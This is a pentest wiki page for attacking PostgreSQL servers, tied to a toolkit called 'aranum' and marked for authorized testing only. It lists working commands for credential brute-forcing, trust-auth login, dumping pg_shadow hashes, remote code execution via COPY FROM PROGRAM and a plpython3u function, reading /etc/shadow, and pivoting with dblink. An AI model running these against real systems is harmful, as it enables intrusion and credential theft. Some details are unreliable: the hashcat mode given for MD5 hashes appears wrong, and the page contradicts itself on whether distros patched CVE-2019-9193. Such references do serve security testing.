---
service: postgres
title: PostgreSQL
ports: 5432
aliases: postgresql, pgsql
---

# PostgreSQL — quick wins

**When you see it:** 5432/tcp open and `psql -h H -U postgres` connects without
a password → trust auth, likely superuser access, and COPY-based RCE is one
statement away. A successful trust login is not the same thing as superuser —
check `rolsuper` and effective membership in `pg_execute_server_program` /
`pg_read_server_files` before picking a post-auth path.

> Authorized testing only. The dispatcher's NSE phase includes
> `pgsql-brute` (an active credential-guessing script that generates auth
> log noise and can trip account-lockout policy) — get authorization
> before pointing it at anything shared. Steps marked ✏️ write to or
> execute on the target.

<!-- v36_25_ref_begin -->

## Dispatcher reference

Per-dispatcher operator reference, mechanically derived from the shipped registry at cut-time. Regenerate with `python3 scripts/_v36_25_wiki_reference.py`.

### Invocation

```sh
OUT=./out ENUM_USER=... ENUM_PASS=... \
  aranumtoolkit/network/enum-postgres.sh <ip[:port]>
```

- Dispatcher script: `aranumtoolkit/network/enum-postgres.sh` (manual-only: false; opt-in gate required: false).
- Default ports (from wiki frontmatter): `5432`.
- Environment gates grepped from the dispatcher source:
  - `ENUM_PASS`
  - `ENUM_USER`

### Tool chain

The dispatcher invokes the following external tool families (from `aranumtoolkit/network/dispatchers.json`):
- `database-client`
- `nmap`
- `nxc`

### Phase catalog

- **1 / discovery** — TCP and protocol reachability
- **2 / enumeration** — PostgreSQL exposure checks

### Validation history

Verdicts carried forward from the cumulative sweeps shipped in `aranumtoolkit/network/dispatcher_validation.json` and the two real-network sweep JSONs under `docs/research/`:

- No real-daemon or mock-listener sweep row for this dispatcher in v17–v19 or v5/v6. See `aranumtoolkit/network/dispatcher_validation.json` for the cumulative registry snapshot.

<!-- v36_25_ref_end -->

## Triage (read-only but authenticated)
```sh
# Banner + empty-password + brute-force (last one is active auth guessing)
nmap -sV -p5432 --script pgsql-info,pgsql-empty-password,pgsql-brute H

# Trust-auth probe — dispatcher tries postgres, admin, and app
PGPASSWORD='' PGCONNECT_TIMEOUT=5 psql -h H -U postgres -d postgres -c "SELECT version();"
PGPASSWORD='' PGCONNECT_TIMEOUT=5 psql -h H -U admin    -d postgres -c "SELECT version();"
PGPASSWORD='' PGCONNECT_TIMEOUT=5 psql -h H -U app      -d postgres -c "SELECT version();"

# Decision gate — verify superuser + role membership before choosing a path
psql -h H -U U -d postgres -At \
  -c "SELECT current_user, session_user;" \
  -c "SELECT rolname, rolsuper, rolcreaterole, rolcreatedb FROM pg_roles;" \
  -c "SELECT datname FROM pg_database WHERE NOT datistemplate;" \
  -c "SELECT pg_has_role(current_user,'pg_execute_server_program','USAGE'),
             pg_has_role(current_user,'pg_read_server_files','USAGE');"

# Hash dump (superuser required)
psql -h H -U U -d postgres -c "SELECT usename, passwd FROM pg_shadow;"
```

**Decision gate after login:** on `rolsuper=t` → COPY FROM PROGRAM and the
untrusted-PL path are both open. On `pg_has_role(... 'pg_execute_server_program')=t`
with `rolsuper=f` → COPY FROM PROGRAM still works on PG 11+. On
`pg_has_role(... 'pg_read_server_files')=t` → file-read via
`pg_read_server_files` / `pg_read_binary_file` only, no exec. A plain
`login` role without any of the above only gets `pg_read_file` within the
data directory and nothing else.

## Quick wins

### Trust authentication — no password
```sh
PGPASSWORD='' psql -h H -U postgres -d postgres
PGPASSWORD='' psql -h H -U admin    -d postgres
```
*Why:* `pg_hba.conf` entries using `trust` for host connections grant any
matching user access with no credential check. Default in some lab/dev deploys.

### Dump password hashes for offline cracking
```sh
psql -h H -U U -d postgres -At \
  -c "SELECT usename, passwd FROM pg_shadow WHERE passwd IS NOT NULL;"
```
*Why:* `pg_shadow` stores MD5 (`md5<hash>`) or SCRAM-SHA-256 hashes — crack
MD5 hashes offline with hashcat mode 28800 (format: `md5<hash>:username`).
Requires superuser.

### COPY FROM PROGRAM — RCE ✏️
```sh
# Postgres 9.3+ (CVE-2019-9193), requires superuser or pg_execute_server_program (11+)
psql -h H -U U -d postgres \
  -c "DROP TABLE IF EXISTS cmd_out;"  \
  -c "CREATE TABLE cmd_out(output text);" \
  -c "COPY cmd_out FROM PROGRAM 'id';" \
  -c "SELECT * FROM cmd_out;"
```
*Why:* `COPY FROM PROGRAM` executes a shell command as the postgres OS user and
captures stdout. Superuser is required on versions prior to 11; PG 11+ allows
members of `pg_execute_server_program`. Patched in distros applying the
CVE-2019-9193 guidance but the SQL syntax itself is not removed.

### File read via pg_read_file
```sh
psql -h H -U U -d postgres \
  -c "SELECT pg_read_file('/etc/passwd');"
# For arbitrary paths (superuser, 9.4+):
psql -h H -U U -d postgres \
  -c "SELECT pg_read_binary_file('/etc/shadow');"
```
*Why:* `pg_read_file` reads files inside the data directory by default;
`pg_read_binary_file` with an absolute path reaches any file readable by the
postgres user. Superuser required.

### Large object file read/write ✏️
```sh
# Read a file via large-object import + export
psql -h H -U U -d postgres \
  -c "SELECT lo_import('/etc/passwd', 1337);" \
  -c "SELECT lo_export(1337, '/tmp/out.txt');" \
  -c "SELECT data FROM pg_largeobject WHERE loid=1337;" \
  -c "SELECT lo_unlink(1337);"  # cleanup
```
*Why:* `lo_import`/`lo_export` provide an alternative file-read path when
`pg_read_binary_file` is unavailable; `lo_export` writes files as the postgres
OS user. Requires superuser.

### Untrusted PL — RCE via plpython3u / plperlu ✏️
```sh
# Check if untrusted languages are installed
psql -h H -U U -d postgres -c "SELECT lanname FROM pg_language WHERE lanpltrusted='f';"

# If plpython3u is available:
psql -h H -U U -d postgres \
  -c "CREATE OR REPLACE FUNCTION rce(cmd text) RETURNS text AS \$\$
      import subprocess; return subprocess.check_output(cmd,shell=True,text=True)
      \$\$ LANGUAGE plpython3u;" \
  -c "SELECT rce('id');"
```
*Why:* `plpython3u` and `plperlu` are untrusted languages that execute with
postgres OS-user context — arbitrary code execution. Requires superuser to
`CREATE FUNCTION ... LANGUAGE plpython3u`.

### dblink — pivot to another Postgres instance
```sh
psql -h H -U U -d postgres \
  -c "SELECT dblink_connect('hostaddr=TARGET_IP port=5432 user=U password=P dbname=postgres');" \
  -c "SELECT * FROM dblink('SELECT current_user') AS t(u text);"
```
*Why:* `dblink` lets you run queries against a second Postgres instance from
within the first — lateral movement when the database server can reach internal
hosts the operator cannot.

## aranum helpers
- `aranumtoolkit/network/enum-postgres.sh` — four-phase: (1) nmap NSE
  `pgsql-info,pgsql-empty-password,pgsql-brute` **fixed at port 5432**
  regardless of `--port`; (2) trust-auth probe via `psql` against each
  parsed target port for users `postgres`, `admin`, `app`; (3) `nxc`/`netexec`
  credential check (only if `nxc` or `netexec` is installed); (4) authenticated
  recon via `psql` — only runs when `ENUM_USER`, `ENUM_PASS`, and `psql` are
  all available, and emits `rolname, rolsuper, rolcreaterole, rolcreatedb` plus
  the non-template database list. No standalone exploit helper — manual steps
  above apply.

## Gotchas
- **Custom-port caveat.** `--port` only affects the psql probes; the NSE
  phase is hardcoded to 5432, so a Postgres on 5433 is scanned only by the
  psql trust-auth and authenticated-recon stages and the dashboard will
  show no nmap artefact for it.
- **Authenticated recon pre-requisites.** `nxc` or `netexec` must be
  installed AND both `ENUM_USER` and `ENUM_PASS` populated AND `psql`
  available, or the authenticated recon stage silently does nothing — a
  silent gap where the operator may think the dispatcher ran recon but it
  didn't.
- **CVE-2019-9193 context.** `COPY FROM PROGRAM` syntax exists in 9.3+;
  pre-11 requires superuser, and 11+ accepts members of
  `pg_execute_server_program`. The CVE itself was contested (upstream's
  position is "this is intended behaviour for a superuser") — distros did
  not patch it out; the wiki's reference above is to the mitigation
  guidance, not to a removed feature.
- `pg_hba.conf` controls access per-address; trust auth is often limited to
  localhost — confirm the remote connection isn't being rejected at the HBA
  layer before assuming weak auth.
- `pg_shadow` requires superuser; non-superuser sessions see `pg_user` (no
  hashes). `pg_authid` also has hashes but is also superuser-only.
- SCRAM-SHA-256 hashes (PG 14+ default) are not crackable with standard
  hashcat modes as of mid-2025 without knowing the salt iteration — MD5
  hashes are the high-value target.
- `pg_read_binary_file` with absolute paths was restricted to superuser in
  PG 11; members of `pg_read_server_files` also qualify in 11+.
- **FDW lateral path.** The dispatcher's `_hints.txt` flags both `dblink`
  and foreign-data wrappers (`postgres_fdw`) as pivot options; FDWs persist
  a mapping after the operator disconnects, which is louder but more durable
  than a `dblink_connect` session.

## Sources
- HackTricks `5432-pentesting-postgresql`; CVE-2019-9193 advisory; PayloadsAllTheThings
  PostgreSQL section; Hackviser PostgreSQL enumeration guide.

If `psql` is not installed the dispatcher skips the authentication-probe leg with a missing-tool note; install postgresql-client before running, since the raw stdlib startup packet cannot forge SCRAM-SHA-256.

<!-- rev10:capabilities:start -->
<!-- synced from enum-postgres.sh @ aranum v0.36.26 on 13DEC2026 by scripts/wiki-sync-capabilities.py — DO NOT HAND-EDIT this block -->

## Capabilities (aranum v0.36.26)

### CLI flags

- `--output`
- `--port`
- `--targets`
- `--timeout`
- `--write`

### External tools used

`nmap`, `psql`

<!-- rev10:capabilities:end -->

<!-- v8_validation:begin -->
<!-- generated by scripts/inject-v8-validation-content.py — DO NOT HAND-EDIT this block -->

## v8 real-network validation (aranum v0.36.31)

**Kind:** REAL-DAEMON — the v8 sweep brings up a real upstream daemon on an internal Docker network and runs `enum-postgres.sh` against its real IP, exactly as it would run against a live engagement target.

**Image:** `postgres:16`

**Wire-protocol surface:** postgres:16 serves PostgreSQL on 5432/tcp.

**Live run (13DEC2026 UTC):** verdict `LIVE-REAL-FINDING`, dispatcher rc=`0`, duration `1.83s`, container IP `172.22.0.2`.

The dispatcher produced evidence against the real daemon — the enumeration logic exercised the real wire protocol and parsed a real response, not a captured-response substitute.

<!-- v8_validation:end -->

